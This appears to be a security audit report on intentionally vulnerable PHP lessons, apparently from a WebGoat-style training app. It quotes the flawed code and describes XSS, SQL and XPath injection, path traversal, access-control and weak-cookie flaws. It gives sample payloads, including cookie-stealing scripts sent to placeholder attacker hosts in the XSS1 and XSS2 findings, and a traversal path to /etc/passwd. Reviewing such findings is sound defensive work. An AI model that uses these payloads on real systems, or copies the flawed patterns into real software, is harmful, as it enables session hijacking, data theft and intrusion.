
## challenges/single/AccessControlMatrix/index.php



### [HIGH] Reflected Cross-Site Scripting (XSS)
- **File**: `challenges/single/AccessControlMatrix/index.php:73`
- **CWE**: CWE-79
- **Evidence**:
```
        if (isset($_POST['user'])) {
            $userId = $this->getUserId($_POST['user']);
            $resource = $_POST['resource'];
            $userRole = \jf::$RBAC->Users->AllRoles($userId);
            $userRoleTitle = $userRole[0]['Title'];

            $string = "<h4>User $_POST[user] [".
                $userRoleTitle."] requested Resource $resource : ";

            if (\jf::Check($resource, $userId)) {

                $string .= "<span class='text-success'>Access Granted</span></h4>";
                if ($resource == "account_manager" && $userId != ($this->getUserId("Mark"))) {
                    $this->setCompleted(true);
                }

            } else {
                $string .= "<span class='text-danger'>Access Denied</span></h4>";
            }

            $this->htmlContent .= $string;
        }
```
- **Explanation**: The `$_POST['user']` and `$resource` values are concatenated directly into an HTML string and appended to `$this->htmlContent` without HTML encoding or output escaping. If the resulting HTML is rendered in the browser, an attacker can submit values such as `<script>alert(1)</script>` in `user` or `resource` and have the payload execute in the victim’s browser. This can lead to session hijacking, credential theft, or actions performed in the context of the authenticated lesson user.

### [HIGH] Broken Access Control (Insecure RBAC Assignment)
- **File**: `challenges/single/AccessControlMatrix/index.php:139`
- **CWE**: CWE-269
- **Evidence**:
```
        $permId5 = \jf::$RBAC->Permissions->Add('account_manager', 'Account Manager lesson AccessControlMatrix', $permId0);


        $roleId0 = \jf::$RBAC->Roles->Add('root_lesson_AccessControlMatrix', 'Root lesson AccessControlMatrix');
        $roleId1 = \jf::$RBAC->Roles->Add('public', 'Public lesson AccessControlMatrix', $roleId0);
        $roleId2 = \jf::$RBAC->Roles->Add('user', 'User lesson AccessControlMatrix', $roleId0);
        $roleId3 = \jf::$RBAC->Roles->Add('manager', 'Manager lesson AccessControlMatrix', $roleId0);
        $roleId4 = \jf::$RBAC->Roles->Add('admin', 'Administrator lesson AccessControlMatrix', $roleId0);

        \jf::$RBAC->Permissions->Assign($roleId0, $permId0);

        \jf::$RBAC->Permissions->Assign($roleId1, $permId1);
        \jf::$RBAC->Permissions->Assign($roleId2, $permId2);
        \jf::$RBAC->Permissions->Assign($roleId3, $permId3);
        \jf::$RBAC->Permissions->Assign($roleId3, $permId4);
        \jf::$RBAC->Permissions->Assign($roleId4, $permId5);
        \jf::$RBAC->Permissions->Assign($roleId2, $permId5);
```
- **Explanation**: The `account_manager` permission (`$permId5`) is assigned to the `user` role (`$roleId2`). Since the lesson’s access decision is based on `\jf::Check($resource, $userId)` (line 76), any user with the `user` role can request `account_manager` and receive “Access Granted.” This grants a low-privilege role access to a sensitive resource intended for privileged users, resulting in privilege escalation and broken access control.

## challenges/single/BusinessLayerAccessControl/index.php



### [CRITICAL] Broken access control in Delete action
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:91`
- **CWE**: CWE-862
- **Evidence**:
```
              } elseif ($_POST['action'] == "Delete") {
                  $loggedUser = $this->getSessionData(self::SESSION_NAME);

                  if ($_POST['user'] == $loggedUser) {
                      //User trying to delete himself. Error!!
                      $this->addErrorMessage("Cannot delete itself");
                  } else {

                      $loggedInUserRole = $this->getRole($loggedUser);
                      if ($loggedInUserRole == "employee") {
                          $this->setCompleted(true);
                      }

                      $this->deleteUser($_POST['user']);
                  }
              }
```
- **Explanation**: The `Delete` handler does not enforce server-side authorization before deleting a user. It only blocks self-deletion and uses the role lookup to mark the lesson complete, not to deny the action. An attacker can send a POST request with `action=Delete` and `user=<target_id>` to delete any account, including managers or admins. The action branch is processed before the session check at line 109, so if no external authentication layer is enforced, this is also reachable unauthenticated. Impact includes arbitrary account deletion, integrity loss, denial of service, and potential privilege escalation or admin lockout.

### [HIGH] Insecure direct object reference in View action
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:202`
- **CWE**: CWE-639
- **Evidence**:
```
    private function showScreen3()
    {

        $userDetails = $this->getUsers($_POST['user']);
```
- **Explanation**: `showScreen3()` is invoked from the POST handler when `action=View` (line 87) without verifying the caller’s session or role. It uses the attacker-controlled `$_POST['user']` value to fetch and render a full user record, exposing first name, last name, street, city, phone, salary, credit card number, and credit card limit. An employee can enumerate user IDs to view data for any user, and the same action path is reachable before the session check if no external authentication layer is present. Impact is unauthorized disclosure of sensitive PII and financial data.

## challenges/single/FailOpenAuthentication/index.php



### [CRITICAL] Fail-Open Authentication via Exception Handling
- **File**: `challenges/single/FailOpenAuthentication/index.php:76`
- **CWE**: CWE-287
- **Evidence**:
```
                  $this->saveSessionData(self::SESSION_NAME, $_POST['username']);

                  try {
                      if ($_POST['username'] == self::USERNAME && $_POST['password'] == self::PASSWORD) {
                          // Login successful using valid credentials
                          // Do nothing
                      } else {
                          // Login not successful. Delete the session, show the message
                          $this->deleteSessionData(self::SESSION_NAME);
                          $this->addErrorMessage("Invalid username or password");
                      }
                  } catch (\Exception $e) {
                      // Because of the exception session
                      // is not deleted and Login in successful
                      $this->setCompleted(true);
                  }
```
- **Explanation**: The application stores the submitted username in the session before authentication succeeds. If an exception occurs while evaluating the authentication condition, the `catch` block does not remove the session data and instead marks the lesson as completed. An attacker can exploit this by submitting `username=webgoat` while omitting the `password` parameter; if the environment converts the undefined-index warning into an exception, the session remains populated and the user is treated as authenticated without a valid password.

## challenges/single/ForcedBrowsing/index.php



### [HIGH] Missing Authorization / Forced Browsing
- **File**: `challenges/single/ForcedBrowsing/index.php:64`
- **CWE**: CWE-862
- **Evidence**:
```
        if (preg_match("#/conf$#", $_REQUEST['__r'])) {
            $this->setCompleted(true);
            $this->showConfig();
        }
```
- **Explanation**: The application determines whether to display the configuration page solely based on a user-controlled request parameter (`__r`) matching a predictable pattern. No authentication, authorization, session validation, or role check is performed before calling `showConfig()`. An attacker can bypass intended access controls by supplying a value such as `__r=/conf` (or any value ending in `/conf`) and gain access to the admin/configuration functionality, potentially exposing or modifying sensitive settings such as admin credentials.

## challenges/single/ForgotPassword/index.php



### [HIGH] Use of Hard-coded Credentials
- **File**: `challenges/single/ForgotPassword/index.php:32`
- **CWE**: CWE-798
- **Evidence**:
```
const USERNAME = "admin";
const FAV_COLOR = "green";
const PASSWORD = "!sj@LHU88&2G";
```
- **Explanation**: The application embeds the admin username, secret question answer, and admin password directly in source code. If source code is disclosed, the credentials are exposed; if the code is reused in another environment, an attacker can use them to authenticate or recover the account. The password is also returned to the user after a trivially bypassable check, making the credential effectively public.

### [HIGH] Weak Password Recovery Mechanism
- **File**: `challenges/single/ForgotPassword/index.php:73`
- **CWE**: CWE-640
- **Evidence**:
```
if ($_POST['username'] == self::USERNAME && $_POST['color'] == self::FAV_COLOR) {
    // If the submission is correct
    $this->setCompleted(true);

    //Remove the form
    $this->htmlContent = substr($this->htmlContent, 0, strpos($this->htmlContent, "<!--BeginForm-->"));

    //Show the password
    $message = "<br><h4>Dear $_POST[username], your password is ".self::PASSWORD." </h4>";
    $this->htmlContent .= $message;
}
```
- **Explanation**: The password is disclosed after only matching a static username and favorite color. There is no verified identity, no time-limited reset token, and no rate limiting or lockout. An attacker can brute-force or guess the small set of possible colors and obtain the admin password, leading to account takeover.

## challenges/single/HTTPOnly/index.php



### [MEDIUM] Sensitive cookie without HttpOnly and Secure flags
- **File**: `challenges/single/HTTPOnly/index.php:60`
- **CWE**: CWE-1004
- **Evidence**:
```
setcookie("unique2u", "SESSION-123456678", null, null, null, null, false);
```
- **Explanation**: The application sets a cookie whose name and value indicate a session identifier (`unique2u=SESSION-123456678`) while explicitly disabling the `HttpOnly` flag and leaving the `Secure` flag unset/false. JavaScript running in the origin can read the cookie via `document.cookie`, so any XSS elsewhere in the application can steal it. Because `Secure` is false, the cookie can also be transmitted over unencrypted HTTP, exposing it to network attackers. If the value is used for authentication or session identification, this can lead to session hijacking; the fixed value additionally makes the cookie predictable.

## challenges/single/HiddenFields/index.php



### [MEDIUM] Broken Access Control via Client-Controllable Hidden Field
- **File**: `challenges/single/HiddenFields/index.php:65`
- **CWE**: CWE-602
- **Evidence**:
```
            $amountCharged = $_POST['quantity'] * $_POST['price'];
            $this->htmlContent .= "<h4>The total amount charged from your Credit Card: $amountCharged</h4>";

            if ($_POST['price'] < 3000) {
                $this->setCompleted(true);
            }
```
- **Explanation**: The server trusts the client-supplied hidden field `price` to calculate the charged amount and to decide whether the lesson is completed. An attacker can intercept the POST request and set `price` to any value below 3000 (for example `1`) while sending a normal `quantity`, causing `setCompleted(true)` to execute without server-side validation of the canonical price. In a real payment flow this would allow arbitrary price tampering and financial loss; in this code it allows unauthorized completion of the lesson.

## challenges/single/LogSpoofing/index.php



### [HIGH] Reflected Cross-Site Scripting (XSS) via Unsanitized Username
- **File**: `challenges/single/LogSpoofing/index.php:73`
- **CWE**: CWE-79
- **Evidence**:
```
            $userName = urldecode($_POST['username']);

            if (strpos($userName, "\n") !== false) {   // If the submission is correct
                $this->setCompleted(true);
                $userName = str_replace("\n", "<br>", $userName);   //To display a new line in HTML
            }
            $this->htmlContent .= " $userName";
```
- **Explanation**: The attacker-controlled `username` value is URL-decoded and then appended directly to `htmlContent` without HTML output encoding or sanitization. The newline check and replacement of `\n` with `<br>` do not neutralize HTML/JavaScript payloads. If `htmlContent` is rendered in the browser, an attacker can submit a value such as `<script>alert(1)</script>` and execute arbitrary JavaScript in the victim's session, enabling session cookie theft, phishing, or actions performed as the victim.

## challenges/single/NumericSQLInjection/index.php



### [CRITICAL] SQL Injection via unsanitized POST parameter
- **File**: `challenges/single/NumericSQLInjection/index.php:147`
- **CWE**: CWE-89
- **Evidence**:
```
            return \jf::SQL("SELECT * FROM ".self::TABLE_NAME. " WHERE station = ".$id); //Notice the concatenation
```
- **Explanation**: The `$id` parameter comes directly from `$_POST['station']` and is concatenated into the SQL query without validation, escaping, or parameterized queries. An attacker can submit a crafted value such as `101 OR 1=1` or `101 UNION SELECT ...` to alter the SQL statement, allowing unauthorized reading, modification, or deletion of database contents depending on database privileges.

### [HIGH] Reflected Cross-Site Scripting via unsanitized POST parameter
- **File**: `challenges/single/NumericSQLInjection/index.php:89`
- **CWE**: CWE-79
- **Evidence**:
```
                SELECT * FROM weather_info WHERE station = $_POST[station]</div></div></div>";
```
- **Explanation**: The `$_POST['station']` value is inserted directly into the HTML output without HTML entity encoding. An attacker can submit a malicious payload such as `<script>alert(1)</script>` in the `station` parameter, causing the script to execute in the victim’s browser. This can lead to session theft, phishing, or actions performed on behalf of the user.

## challenges/single/PathBasedAccessControl/index.php



### [HIGH] Path Traversal / Arbitrary File Read
- **File**: `challenges/single/PathBasedAccessControl/index.php:86`
- **CWE**: CWE-22
- **Evidence**:
```
            $fileName = $_POST['file'];
            $filePath = $allowedDir.$fileName;

            if (file_exists($filePath)) {
                // Add pre tags so that file is displayed in actual format
                $this->htmlContent .= "$fileName<pre>";
                $this->htmlContent .= file_get_contents($filePath);
```
- **Explanation**: The application concatenates the user-supplied `file` POST parameter with the allowed directory path without validating or normalizing the resolved path. An attacker can submit values containing directory traversal sequences (for example, `../../../../etc/passwd` or `../../../../../var/www/config.php`) to read files outside the intended `files/` directory. Because the file contents are then appended to the page, this can expose sensitive files such as configuration files, credentials, source code, or other server-readable files.

## challenges/single/SessionFixation/index.php



## challenges/single/WeakAuthenticationCookie/index.php



### [CRITICAL] Weak and Predictable Authentication Cookie
- **File**: `challenges/single/WeakAuthenticationCookie/index.php`:89
- **CWE**: CWE-330
- **Evidence**:
```
        if (isset($_COOKIE[self::AUTH_COOKIE])) {

            if ($_COOKIE[self::AUTH_COOKIE] == $this->encode(self::USERNAME1.self::SALT)) {
                $this->showWelcomeMessage(self::USERNAME1);
            } elseif ($_COOKIE[self::AUTH_COOKIE] == $this->encode(self::USERNAME2.self::SALT)) {
                $this->showWelcomeMessage(self::USERNAME2);
            } elseif ($_COOKIE[self::AUTH_COOKIE] == $this->encode(self::USERNAME3.self::SALT)) {
                // If the cookie is correctly guessed
                $this->showWelcomeMessage(self::USERNAME3);
                $this->setCompleted(true);
            }
        }
    }

    /**
     * Function to remove the HTML form from
     * the variable $htmlContent
     */
    private function removeHTMLForm()
    {
        $this->htmlContent = substr($this->htmlContent, 0, strpos($this->htmlContent, "<!--LoginForm"));
    }

    /**
     * Function to show welcome message if the
     * user is logged in
     */
    private function showWelcomeMessage($name)
    {
        $this->removeHTMLForm();
        $this->htmlContent .= "<h4>Welcome $name! You have been logged in.</h4><br>
        <form method='POST'><input type='submit' name='logout' value='Logout' class='btn btn-default'></form>";
    }

    /**
     * Function to encode a cookie by incrementing
     * each character by one
     *
     * @param string $string String to be encoded
     *
     * @return string Encoded string
     */
    private function encode($string)
    {
        for ($i = 0; $i < strlen($string); $i++) {
            $string[$i] = chr(ord($string[$i]) + 1);
        }

        return strrev($string);
    }
```
- **Explanation**: The application authenticates users solely by checking whether the `AuthCookie` value equals a deterministic encoding of `username + SALT`. The `encode()` function is only a simple character shift and reversal, and `SALT` is a fixed constant. An attacker can compute the valid cookie value for `alice` (or any known username) without logging in and send it as `AuthCookie`. This bypasses authentication entirely and grants access as the target user.

### [HIGH] Hard-coded Credentials Used for Authentication
- **File**: `challenges/single/WeakAuthenticationCookie/index.php`:32
- **CWE**: CWE-798
- **Evidence**:
```
    const USERNAME1 = "webgoat";
    const USERNAME2 = "owasp";
    const USERNAME3 = "alice";
    const SALT = "12345";
```
- **Explanation**: The usernames and password-equivalent values are embedded directly in the source code, and the login logic accepts `webgoat/webgoat` and `owasp/owasp` as valid credentials. Anyone who can read the source or infer these values can authenticate. The hard-coded `SALT` also directly supports forgery of the authentication cookie.

### [MEDIUM] Authentication Cookie Set Without HttpOnly or Secure Flags
- **File**: `challenges/single/WeakAuthenticationCookie/index.php`:72
- **CWE**: CWE-1004
- **Evidence**:
```
                setcookie(self::AUTH_COOKIE, $this->encode(self::USERNAME1.self::SALT));
```
- **Explanation**: The authentication cookie is set using `setcookie()` with no explicit `HttpOnly`, `Secure`, or `SameSite` attributes. As a result, the cookie can be accessed from JavaScript and may be transmitted over an insecure channel if the site is served over HTTP. If an attacker obtains the cookie through XSS, malicious script injection, or network interception, they can replay it and hijack the authenticated session.

## challenges/single/XPATHInjection/index.php



### [CRITICAL] XPath Injection
- **File**: `challenges/single/XPATHInjection/index.php:70`
- **CWE**: CWE-643
- **Evidence**:
```
$employees = $xml->xpath("/employees/employee[loginID='$_POST[username]' and passwd='$_POST[pass]']");
```
- **Explanation**: User-supplied `$_POST['username']` and `$_POST['pass']` are concatenated directly into an XPath expression without escaping or parameterization. An attacker can inject XPath syntax such as a tautology predicate to bypass the login check and force the query to return employee nodes. Because matching nodes are iterated and their `loginID`, `accountno`, and `salary` values are emitted into the page, this can lead to authentication bypass and disclosure of sensitive employee data.

## challenges/single/XSS1/index.php



### [HIGH] Reflected Cross-Site Scripting (XSS)
- **File**: `challenges/single/XSS1/index.php:71`
- **CWE**: CWE-79
- **Evidence**:
```
$pin = $_POST['pin'];

if (!is_numeric($pin) || (strlen($pin) != 3)) {
    $message = "Sorry, the pin '$pin' is Invalid";
    $this->htmlContent .= "<div class='text-center alert alert-danger'>$message</div>";
```
- **Explanation**: The user-supplied `$_POST['pin']` value is embedded directly into the generated HTML error message without output encoding. An attacker can submit a malicious payload such as `<script>document.location='http://attacker/?c='+document.cookie</script>` as the `pin` parameter. Because the input fails the numeric/length checks, it is reflected back into the page and executed in the victim's browser, allowing session cookie theft, account takeover, or other client-side attacks.

## challenges/single/XSS2/index.php



### [HIGH] Stored Cross-Site Scripting (XSS)
- **File**: `challenges/single/XSS2/index.php`:78
- **CWE**: CWE-79
- **Evidence**:
```
                $this->htmlContent .= "<li>$message[message]</li>";
```
- **Explanation**: The application stores user-supplied values from `$_POST['message']` in the database and later outputs them directly into HTML without escaping or sanitization. An attacker can submit a message containing JavaScript or malicious HTML, such as `<script>document.location='http://attacker.example/?c='+document.cookie</script>`. When any user views the message list, the payload executes in their browser, allowing session hijacking, phishing, credential theft, or other client-side attacks.

## challenges/single/XSS3/index.php



### [HIGH] Cross-Site Scripting via Unsanitized Message Input
- **File**: `challenges/single/XSS3/index.php:62`
- **CWE**: CWE-79
- **Evidence**:
```
if (isset($_POST['submit'])) {
    $this->addMessage($_POST['message']);
}
```
- **Explanation**: The code passes the raw `$_POST['message']` value into the lesson's message handling without validation, sanitization, or output encoding. When the message is rendered in the browser as part of the lesson output, an attacker can submit a crafted POST request containing JavaScript/HTML. The payload executes in the victim's session context, enabling session cookie theft, account actions, or further DOM-based XSS.
